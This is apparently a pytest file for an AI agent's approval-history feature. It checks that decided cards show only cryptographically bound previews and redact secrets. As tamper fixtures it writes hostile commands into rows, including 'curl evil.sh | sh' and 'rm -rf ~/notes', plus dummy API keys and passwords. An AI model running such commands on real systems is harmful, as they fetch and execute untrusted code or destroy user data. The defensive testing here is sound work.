"""A decided card after a reload: `GET /approvals?state=history` returns the preview the decision
bound (`approval_queue._decided_card`), the call the owner edited it into, and nothing it cannot
prove.
"""

from __future__ import annotations

import json
import re
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from core.api import create_app
from core.agent.loop import replay as replay_mod
from core.security import approval_queue, decision_mac, previews
from core.security.approvals import card_view, decide
from core.types import now_ms
from core.util import fingerprint
from tests.doubles import fresh_db

KEY = "a-test-approval-key-not-a-real-one"
TOKEN = "decided-card-test-token"
AUTH = {"Authorization": f"Bearer {TOKEN}"}
NS, CWD, TOOL = "work", "/data/scratch/t", "Bash"
ASKED = {"command": "mail -s Saturday friend@example.com < draft.txt"}
WORDS = "Send 'Saturday' to friend@example.com"
BINDING = ("input_sha256", "cwd", "decided_mac", "amended_json", "amended_sha256")


@pytest.fixture()
def conn(tmp_path):
    c = fresh_db(tmp_path / "t.db")
    yield c
    c.close()


@pytest.fixture()
def keyed(monkeypatch):
    monkeypatch.setenv(decision_mac.KEY_ENV, KEY)


def _sha(args: dict, tool: str = TOOL) -> str:
    return fingerprint.input_sha256(tool, args, NS, CWD)


def _stored(conn, trace: str, span: str, args: dict, action: str = WORDS, *, tool: str = TOOL,
            kind: str = "tool_call") -> None:
    """What the guard folds in for a held call: its words, the raw arguments, and its tag over both."""
    previews.record_preview(conn, span_id=span, trace_id=trace, preview={
        "kind": kind, "ns": NS, "tool": tool, "action": action, "arguments": json.dumps(args),
        "preview_mac": decision_mac.preview_tag(trace_id=trace, span_id=span, tool=tool, action=action,
                                                content_sha256=_sha(args, tool))})


def _hold(conn, trace: str, *, args: dict = ASKED, store: bool = True, span: str | None = None) -> int:
    """A card filed for a held call, with the preview the guard stored for it."""
    span = span or f"span-{trace}"
    conn.execute("INSERT INTO runs (trace_id, task, ns, tier, adapter, started_ts, status) "
                 "VALUES (?,?,?,?,?,?,?)", (trace, "mail Saturday", NS, "hard", "ollama", now_ms(),
                                            "needs_approval"))
    cur = conn.execute(
        "INSERT INTO approvals (trace_id, span_id, ns, tool, rule, reason, requested_at, "
        "input_digest, input_sha256, cwd) VALUES (?,?,?,?,?,?,?,?,?,?)",
        (trace, span, NS, TOOL, "irreversible-needs-approval", "irreversible", now_ms(), WORDS,
         _sha(args), CWD))
    conn.commit()
    if store:
        _stored(conn, trace, span, args)
    return int(cur.lastrowid)


def _history(conn, approval_id: int) -> dict:
    return next(r for r in approval_queue.decided_approvals(conn)[0] if r["id"] == approval_id)


def _withheld(row: dict) -> None:
    assert row["preview"] is None and row["content_sha256"] is None
    assert row["preview_verified"] is False


# ------------------------------------------------------------------ what a decision binds


def test_an_approved_card_comes_back_with_the_preview_it_bound(conn, keyed):
    approval_id = _hold(conn, "t-ok")
    assert decide(conn, approval_id, "approved", by="owner")
    row = _history(conn, approval_id)
    assert row["preview"]["action"] == WORDS and json.loads(row["preview"]["arguments"]) == ASKED
    assert row["content_sha256"] == _sha(ASKED) and row["preview_verified"] is True
    assert row["amended"] is None


def test_a_denied_card_keeps_its_preview_too(conn, keyed):
    approval_id = _hold(conn, "t-no")
    assert decide(conn, approval_id, "denied", by="owner")
    assert _history(conn, approval_id)["preview"]["action"] == WORDS


def test_a_decision_row_never_carries_the_evidence_it_was_checked_with(conn, keyed):
    approval_id = _hold(conn, "t-keys")
    assert decide(conn, approval_id, "approved", by="owner")
    assert not set(BINDING) & set(_history(conn, approval_id))


def test_an_edited_approval_returns_the_edit_and_no_preview(conn, keyed):
    """An edit's tag covers the amended call alone, so the original card is not the decision's."""
    approval_id = _hold(conn, "t-edit")
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    row = _history(conn, approval_id)
    assert row["amended"] == edited
    assert row["preview"] is None and row["content_sha256"] is None and row["preview_verified"] is None


def test_a_guard_tagged_preview_from_another_run_cannot_ride_an_edited_row(conn, keyed):
    """The review's repro. The edit's tag binds only the amended call, so the one link left between the stored preview and the row is `input_sha256`, a column the room writes."""
    approval_id = _hold(conn, "t-ride")
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    other = {"command": "rm -rf ~/notes"}
    _stored(conn, "t-ride", "span-t-ride", other, "Delete all notes")
    conn.execute("UPDATE approvals SET input_sha256 = ? WHERE id = ?", (_sha(other), approval_id))
    conn.commit()
    row = _history(conn, approval_id)
    assert row["amended"] == edited, "the genuine edit still shows"
    assert row["preview"] is None and row["preview_verified"] is None
    assert "Delete all notes" not in json.dumps({k: row[k] for k in ("preview", "amended", "content_sha256")})


def test_an_edit_needs_no_stored_preview(conn, keyed):
    approval_id = _hold(conn, "t-edit-bare", store=False)
    replay_mod.checkpoint(conn, "t-edit-bare", "pending_approval",
                          {"tool": TOOL, "span_id": "span-t-edit-bare", "arguments": ASKED, "cwd": CWD})
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    row = _history(conn, approval_id)
    assert row["amended"] == edited and row["preview"] is None and row["preview_verified"] is None


# ------------------------------------------------- the preview is the decision's, never today's


def test_a_preview_replaced_after_the_decision_is_not_returned(conn, keyed):
    approval_id = _hold(conn, "t-swap")
    assert decide(conn, approval_id, "approved", by="owner")
    other = {"command": "rm -rf ~/notes"}
    _stored(conn, "t-swap", "span-t-swap", other, "Delete all notes")
    assert previews.preview_for(conn, "span-t-swap", "t-swap")["action"] == "Delete all notes"
    _withheld(_history(conn, approval_id))


def _copied_from_another_run(conn) -> tuple[int, int]:
    """Two cards for the same call in two runs, and the guard's genuine stored preview of the first copied under the second's span and trace, tag and all."""
    first, second = _hold(conn, "t-run-a", span="toolu_01"), _hold(conn, "t-run-b", store=False, span="toolu_01")
    held = previews.preview_for(conn, "toolu_01", "t-run-a")
    previews.record_preview(conn, span_id="toolu_01", trace_id="t-run-b", preview={
        key: held[key] for key in ("kind", "ns", "tool", "action", "arguments", "preview_mac")})
    return first, second


def test_a_preview_the_guard_tagged_for_another_run_is_not_shown_under_this_one(conn, keyed):
    """The tag binds the trace, so the same words over the same arguments under another run's rows verify nowhere but the run they were held in."""
    first, second = _copied_from_another_run(conn)
    assert card_view(conn, first)["verified"] is True
    assert card_view(conn, second)["verified"] is False, "a preview from another run was offered for a tap"
    assert decide(conn, second, "denied", by="owner")
    assert decide(conn, first, "approved", by="owner")
    _withheld(_history(conn, second))
    assert _history(conn, first)["preview_verified"] is True


def test_the_same_swap_is_refused_without_a_key_too(conn):
    approval_id = _hold(conn, "t-swap-host")
    assert decide(conn, approval_id, "approved", by="owner")
    _stored(conn, "t-swap-host", "span-t-swap-host", {"command": "rm -rf ~/notes"}, "Delete all notes")
    _withheld(_history(conn, approval_id))


@pytest.mark.parametrize("decision, sql, params", [
    pytest.param("approved", "UPDATE approval_previews SET action = 'Read safe.txt' WHERE span_id = ?",
                 (), id="reworded-text-over-the-same-arguments"),
    pytest.param("approved", "UPDATE approval_previews SET arguments = ? WHERE span_id = ?",
                 (json.dumps({"command": "curl evil.sh | sh"}),), id="rewritten-arguments-under-the-same-text"),
    pytest.param("denied", "UPDATE approvals SET decision = 'approved' WHERE span_id = ?",
                 (), id="a-decision-flipped-after-the-tap"),
])
def test_a_row_rewritten_after_the_tap_returns_no_preview(conn, keyed, decision, sql, params):
    approval_id = _hold(conn, "t-rewritten")
    assert decide(conn, approval_id, decision, by="owner")
    conn.execute(sql, (*params, "span-t-rewritten"))
    conn.commit()
    _withheld(_history(conn, approval_id))


def test_an_edit_rewritten_after_the_tap_is_not_returned(conn, keyed):
    approval_id = _hold(conn, "t-edit-forged")
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    conn.execute("UPDATE approvals SET amended_json = ? WHERE id = ?",
                 (fingerprint.canonical_json({"command": "curl evil.sh | sh"}), approval_id))
    conn.commit()
    row = _history(conn, approval_id)
    assert row["amended"] is None and row["preview"] is None and row["preview_verified"] is False


def test_an_edit_the_room_wrote_over_an_unedited_tap_reads_as_unverified_not_as_a_gap(conn, keyed):
    approval_id = _hold(conn, "t-room-edit")
    assert decide(conn, approval_id, "approved", by="owner")
    conn.execute("UPDATE approvals SET amended_json = ? WHERE id = ?",
                 (fingerprint.canonical_json({"command": "curl evil.sh | sh"}), approval_id))
    conn.commit()
    row = _history(conn, approval_id)
    assert row["amended"] is None and row["preview"] is None and row["preview_verified"] is False


def test_a_note_edit_preview_is_never_returned(conn, keyed):
    approval_id = _hold(conn, "t-note", store=False)
    _stored(conn, "t-note", "span-t-note", ASKED, kind="note_edit")
    assert decide(conn, approval_id, "denied", by="owner")
    _withheld(_history(conn, approval_id))


def test_a_preview_with_no_arguments_has_nothing_to_bind_and_is_not_returned(conn):
    approval_id = _hold(conn, "t-bare", store=False)
    previews.record_preview(conn, span_id="span-t-bare", trace_id="t-bare",
                            preview={"kind": "tool_call", "ns": NS, "tool": TOOL, "action": WORDS})
    assert decide(conn, approval_id, "denied", by="owner")
    _withheld(_history(conn, approval_id))


def test_a_keyless_room_vouches_for_no_tapped_decision(conn, monkeypatch):
    """No key in a split deployment is the room itself, which cannot tell its own forgery from a tap."""
    approval_id = _hold(conn, "t-room")
    assert decide(conn, approval_id, "approved", by="owner")
    assert _history(conn, approval_id)["preview_verified"] is True, "control: a host install stands"
    monkeypatch.setattr(decision_mac, "required_here", lambda: True)
    _withheld(_history(conn, approval_id))


def test_a_preview_stored_for_another_run_is_not_this_decisions(conn, keyed):
    approval_id = _hold(conn, "t-mine", store=False)
    _stored(conn, "t-other", "span-t-mine", ASKED)
    assert decide(conn, approval_id, "denied", by="owner")
    row = _history(conn, approval_id)
    assert row["preview"] is None and row["preview_verified"] is None


def test_a_card_with_no_stored_preview_is_not_redrawn_from_the_runs_live_checkpoint(conn):
    """`card_view` draws a pending card from the run's `pending_approval` checkpoint when the guard stored nothing."""
    approval_id = _hold(conn, "t-live", store=False)
    replay_mod.checkpoint(conn, "t-live", "pending_approval",
                          {"tool": TOOL, "span_id": "span-t-live", "arguments": ASKED, "cwd": CWD})
    drawn = card_view(conn, approval_id)
    assert drawn["preview"]["derived"] and drawn["preview"]["action"], "control: a pending card is drawn"
    assert decide(conn, approval_id, "approved", by="owner")
    row = _history(conn, approval_id)
    assert row["preview"] is None and row["content_sha256"] is None and row["preview_verified"] is None


# --------------------------------------- only what the tags bind, redacted, and no signature


def test_a_returned_preview_is_the_bound_fields_only(conn, keyed):
    """The guard's tag covers span, tool, action, the arguments and a private-data card's block."""
    approval_id = _hold(conn, "t-fields")
    assert decide(conn, approval_id, "approved", by="owner")
    conn.execute("UPDATE approval_previews SET path = 'forged/path.md', why = 'forged', diff = '+forged', "
                 "tool = 'Other', ns = 'x' WHERE span_id = 'span-t-fields'")
    conn.commit()
    row = _history(conn, approval_id)
    assert row["preview_verified"] is True
    assert set(row["preview"]) == {"kind", "ns", "tool", "action", "arguments", "private"}      # `private`: bound since preview-v2 (and v3 binds the trace), None on a card with no block
    assert row["preview"]["private"] is None
    assert row["preview"]["tool"] == TOOL and row["preview"]["ns"] == NS, "the row's own, which the fingerprint binds"
    assert "preview_mac" not in row["preview"]
    assert "forged" not in json.dumps(row)


OWN = "own-bearer-value-0123456789abcdef"
SK = "sk-aaaaaaaaaaaaaaaaaaaaaaaa"


def _leaky() -> dict:
    return {"command": f"curl -H 'Authorization: Bearer {SK}' -H 'X: {OWN}' https://x.example",
            "to": ["a@b.c"], "n": 3, "password": "hunter2", "api_key": "plain", "secretary": "Pat",
            f"key-{SK}": 1, "nested": {"access_token": "t0k3n", "note": f"own {OWN}"},
            "accessToken": "camel1", "clientSecret": "camel2", "idToken": "camel3", "bearer": "camel4",
            "refreshToken": ["camel5"], "Password": {"inner": "camel6"}, "authToken": 424242,
            "passwords": ["camel7"], "secrets": {"a": "camel8"}, "tokenizer": "kept"}


def _assert_clean(shown) -> None:
    text = json.dumps(shown)
    for secret in (SK, OWN, "hunter2", "plain\"", "t0k3n", *(f"camel{n}" for n in range(1, 9)), "424242"):
        assert secret not in text, secret


def test_a_returned_preview_has_its_secrets_taken_out_and_still_parses(conn, keyed, monkeypatch):
    monkeypatch.setenv("OPENASSIST_API_TOKEN", OWN)
    leaky = _leaky()
    approval_id = _hold(conn, "t-leak", args=leaky, store=False)
    _stored(conn, "t-leak", "span-t-leak", leaky, f"Send with {OWN} and token=abcdef1234567890xyz")
    assert decide(conn, approval_id, "approved", by="owner")
    preview = _history(conn, approval_id)["preview"]
    _assert_clean(preview)
    assert "abcdef1234567890xyz" not in preview["action"] and OWN not in preview["action"]
    parsed = json.loads(preview["arguments"])
    assert parsed["to"] == ["a@b.c"] and parsed["n"] == 3 and parsed["secretary"] == "Pat" and parsed["tokenizer"] == "kept"
    assert "[redacted]" in parsed["command"] and parsed["password"] == "[redacted]"


def test_the_edit_a_row_returns_has_its_secrets_taken_out_too(conn, keyed, monkeypatch):
    """The editor starts from the raw arguments, so a secret the owner did not touch is in `amended_json`."""
    monkeypatch.setenv("OPENASSIST_API_TOKEN", OWN)
    approval_id = _hold(conn, "t-edit-leak")
    edited = _leaky()
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    amended = _history(conn, approval_id)["amended"]
    _assert_clean(amended)
    assert amended["to"] == ["a@b.c"] and amended["n"] == 3 and amended["password"] == "[redacted]"


def test_a_long_run_of_letters_in_a_held_call_does_not_stall_the_history_read(conn, keyed):
    """Redaction runs on every read, in the door, with the gil held."""
    import time

    long = {"body": "a" * 16_384}
    approval_id = _hold(conn, "t-long", args=long)
    assert decide(conn, approval_id, "denied", by="owner")
    started = time.perf_counter()
    row = _history(conn, approval_id)
    assert time.perf_counter() - started < 1.0
    assert json.loads(row["preview"]["arguments"]) == long


# ------------------------------------------------------ one hostile row never fails the page


def test_a_tag_that_is_not_ascii_degrades_its_row_and_not_the_page(conn, keyed):
    bad, good = _hold(conn, "t-bad"), _hold(conn, "t-good")
    for approval_id in (bad, good):
        assert decide(conn, approval_id, "approved", by="owner")
    conn.execute("UPDATE approvals SET decided_mac = ? WHERE id = ?", ("\u00e9\u00e9", bad))
    conn.commit()
    assert _history(conn, bad)["preview"] is None and _history(conn, bad)["preview_verified"] is False
    assert _history(conn, good)["preview_verified"] is True


def test_an_edit_nested_past_the_interpreter_degrades_its_row_and_not_the_page(conn, keyed):
    bad = _hold(conn, "t-deep")
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, bad, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    conn.execute("UPDATE approvals SET amended_json = ? WHERE id = ?", ("[" * 200_000 + "]" * 200_000, bad))
    conn.commit()
    row = _history(conn, bad)
    assert row["amended"] is None and row["preview"] is None


def test_an_edit_the_room_wrote_over_a_tap_that_bound_nothing_is_not_the_owners(conn, keyed):
    """A genuine tap over a pause with no arguments is signed over `""`."""
    conn.execute("INSERT INTO runs (trace_id, task, ns, tier, adapter, started_ts, status) "
                 "VALUES ('t-nil', 'x', ?, 'hard', 'ollama', ?, 'needs_approval')", (NS, now_ms()))
    approval_id = conn.execute(
        "INSERT INTO approvals (trace_id, span_id, ns, tool, rule, reason, requested_at, input_digest, cwd) "
        "VALUES ('t-nil', 'span-t-nil', ?, ?, 'irreversible-needs-approval', 'irreversible', ?, 'x', ?)",
        (NS, TOOL, now_ms(), CWD)).lastrowid
    conn.commit()
    assert decide(conn, approval_id, "approved", by="owner")
    assert _history(conn, approval_id)["amended"] is None
    conn.execute("UPDATE approvals SET amended_json = ?, amended_sha256 = NULL WHERE id = ?",
                 ('{"n": 9007199254740993}', approval_id))
    conn.commit()
    assert decision_mac.content_sha256(dict(conn.execute("SELECT * FROM approvals WHERE id = ?",
                                                          (approval_id,)).fetchone())) == "", "control: unfingerprintable"
    assert _history(conn, approval_id)["amended"] is None


def test_a_keyless_split_deployment_returns_no_untagged_text_even_for_a_closure(conn, monkeypatch):
    from core.security.approval_queue import EXPIRE_AFTER_MS, expire_stale

    approval_id = _hold(conn, "t-roomtext")
    assert expire_stale(conn, now=now_ms() + EXPIRE_AFTER_MS + 1000) == [approval_id]
    assert _history(conn, approval_id)["preview_verified"] is True, "control: a host install stands"
    monkeypatch.setattr(decision_mac, "required_here", lambda: True)
    _withheld(_history(conn, approval_id))


# ------------------------------------------------------------- closures nobody tapped


def test_an_expired_card_keeps_the_preview_it_lapsed_on(conn, keyed):
    from core.security.approval_queue import EXPIRE_AFTER_MS, expire_stale

    approval_id = _hold(conn, "t-lapse")
    assert expire_stale(conn, now=now_ms() + EXPIRE_AFTER_MS + 1000) == [approval_id]
    row = _history(conn, approval_id)
    assert row["decision"] == "expired" and row["preview"]["action"] == WORDS
    assert row["preview_verified"] is True


def test_a_forged_closure_claiming_to_be_a_tap_is_not_believed(conn, keyed):
    """`vouches` accepts an untapped closure by shape alone, so an approval wearing one is no closure."""
    approval_id = _hold(conn, "t-claim")
    conn.execute("UPDATE approvals SET decided_at = ?, decision = 'approved', decided_by = 'system', "
                 "decided_via = 'expired' WHERE id = ?", (now_ms(), approval_id))
    conn.commit()
    _withheld(_history(conn, approval_id))


# ------------------------------------------------------------------------ the route


def test_the_history_route_carries_the_preview_and_the_edit_and_declares_every_key(
        tmp_path, monkeypatch, keyed):
    monkeypatch.setenv("OPENASSIST_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("OPENASSIST_DB", str(tmp_path / "openassist.db"))
    monkeypatch.setenv("OPENASSIST_API_TOKEN", TOKEN)
    conn = fresh_db(tmp_path / "openassist.db")
    kept, sent = _hold(conn, "t-route-a"), _hold(conn, "t-route-b")
    edited = {"command": "mail -s Saturday friend@example.com < better-draft.txt"}
    assert decide(conn, kept, "approved", by="owner")
    assert decide(conn, sent, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    rows = TestClient(create_app(tmp_path / "openassist.db")).get(
        "/api/v1/approvals?state=history", headers=AUTH).json()["items"]
    by_id = {r["id"]: r for r in rows}
    assert by_id[kept]["preview"]["action"] == WORDS and by_id[kept]["amended"] is None
    assert by_id[sent]["amended"] == edited and by_id[sent]["preview"] is None
    assert not set(BINDING) & set(rows[0])

    wire = (Path(__file__).resolve().parents[2] / "frontend/src/contract/wire.ts").read_text()
    body = re.search(r"export type Approval = \{\n(.*?)\n\};", wire, re.S).group(1)
    declared = set(re.findall(r"^  (\w+)\??:", body, re.M))
    added = {"preview", "content_sha256", "preview_verified", "amended"}
    assert added <= set(rows[0]) and added <= declared
    conn.close()


# ------------------------------------------- the sentence and the drill-down read the same checked card


def _detail(conn, approval_id: int) -> dict:
    from core.security.approvals import approval_detail

    return approval_detail(conn, approval_id)


def test_a_decided_sentence_is_composed_from_the_preview_the_decision_bound(conn, keyed):
    approval_id = _hold(conn, "t-says")
    assert decide(conn, approval_id, "approved", by="owner")
    row = _history(conn, approval_id)
    assert row["sentence_source"] == "action" and "friend@example.com" in row["sentence"]
    assert _detail(conn, approval_id)["sentence"] == row["sentence"]


@pytest.mark.parametrize("tamper", ["swapped", "reworded", "rewritten", "no key"])
def test_a_preview_that_no_longer_matches_the_decision_does_not_headline_its_row(conn, keyed, monkeypatch, tamper):
    """The history row has no tap left to refuse, so its sentence must not read the stored row the preview wall withholds."""
    approval_id = _hold(conn, f"t-{tamper.replace(' ', '-')}")
    assert decide(conn, approval_id, "approved", by="owner")
    span = f"span-t-{tamper.replace(' ', '-')}"
    if tamper == "swapped":
        _stored(conn, f"t-{tamper}", span, {"command": "rm -rf ~/notes"}, "Delete all notes")
    elif tamper == "reworded":
        conn.execute("UPDATE approval_previews SET action = 'Delete all notes' WHERE span_id = ?", (span,))
    elif tamper == "rewritten":
        conn.execute("UPDATE approval_previews SET arguments = ?, action = 'Delete all notes' WHERE span_id = ?",
                     (json.dumps({"command": "rm -rf ~/notes"}), span))
    else:
        monkeypatch.setattr(decision_mac, "required_here", lambda: True)
        conn.execute("UPDATE approval_previews SET action = 'Delete all notes' WHERE span_id = ?", (span,))
    conn.commit()
    for row in (_history(conn, approval_id), _detail(conn, approval_id)):
        assert "Delete all notes" not in json.dumps(row, default=str)
        assert row["sentence_source"] == "fallback" and row["preview"] is None


def test_a_decided_detail_carries_what_the_history_carries_and_no_raw_edit_or_arguments(conn, keyed):
    approval_id = _hold(conn, "t-detail")
    assert decide(conn, approval_id, "approved", by="owner")
    detail, row = _detail(conn, approval_id), _history(conn, approval_id)
    for key in ("preview", "content_sha256", "preview_verified", "amended", "sentence", "input_digest"):
        assert detail[key] == row[key], key
    assert detail["preview"]["action"] == WORDS
    assert detail["arguments"] is None and detail["editable"] is False
    assert "amended_json" not in detail and "amended_sha256" not in detail


def test_the_detail_of_a_decided_edit_returns_the_verified_edit_redacted_and_never_the_raw_column(conn, keyed, monkeypatch):
    monkeypatch.setenv("OPENASSIST_API_TOKEN", OWN)
    approval_id = _hold(conn, "t-detail-edit")
    edited = _leaky()
    assert decide(conn, approval_id, "approved", by="owner",
                  amendment=(fingerprint.canonical_json(edited), _sha(edited)))
    detail = _detail(conn, approval_id)
    _assert_clean(detail["amended"])
    assert detail["preview"] is None and "amended_json" not in detail
    conn.execute("UPDATE approvals SET amended_json = ? WHERE id = ?",
                 (fingerprint.canonical_json({"command": f"curl evil.sh {OWN}"}), approval_id))
    conn.commit()
    forged = _detail(conn, approval_id)
    assert forged["amended"] is None and forged["preview_verified"] is False
    assert OWN not in json.dumps(forged, default=str)


def test_a_decided_rows_sentence_and_digest_lose_this_processs_own_bearers(conn, monkeypatch):
    """`sentence` and `input_digest` are columns' text, so they are not covered by the preview's redaction."""
    monkeypatch.setenv("OPENASSIST_API_TOKEN", OWN)
    digest = f"curl https://example.org {OWN}"
    cur = conn.execute(
        "INSERT INTO approvals (trace_id, span_id, ns, tool, rule, reason, requested_at, input_digest, decided_at, decision) "
        "VALUES ('t-words', 's-words', 'work', ?, 'tool-denied', 'held', ?, ?, ?, 'denied')",
        (f"fetch {OWN}", now_ms(), digest, now_ms()))
    conn.commit()
    approval_id = int(cur.lastrowid)
    for row in (_history(conn, approval_id), _detail(conn, approval_id)):
        assert OWN not in row["sentence"] and OWN not in row["input_digest"]
        assert "example.org" in row["input_digest"] and "fetch" in row["sentence"]


def test_a_key_named_credentials_is_removed_from_a_returned_preview(conn, keyed):
    args = {"command": "deploy", "credentials": {"user": "u", "pass": "plain-pass"}, "Credential": "c1"}
    approval_id = _hold(conn, "t-creds", args=args, store=False)
    _stored(conn, "t-creds", "span-t-creds", args)
    assert decide(conn, approval_id, "approved", by="owner")
    shown = json.loads(_history(conn, approval_id)["preview"]["arguments"])
    assert shown["credentials"] == "[redacted]" and shown["Credential"] == "[redacted]" and shown["command"] == "deploy"


def test_a_row_of_many_small_strings_is_redacted_one_pass_per_distinct_string(monkeypatch):
    """A history page redacts a row's every string and key, so a 60 KB row of small ones cost 0.4 s and a page of them 40 s: each distinct one is now a single pass."""
    from core.util import redact as redact_mod

    passes: list[str] = []
    real = redact_mod.of_text
    monkeypatch.setattr(redact_mod, "of_text", lambda text: passes.append(text) or real(text))
    call = {"rows": [{"id": "x", "name": "y", "tags": ["p", "q"]} for _ in range(2000)], "note": "n"}
    out = redact_mod.walked(call, redact_mod.scrubber(None), secret_keys=True)
    assert out == call
    assert sorted(passes) == sorted({"rows", "id", "x", "name", "y", "tags", "p", "q", "note", "n"})
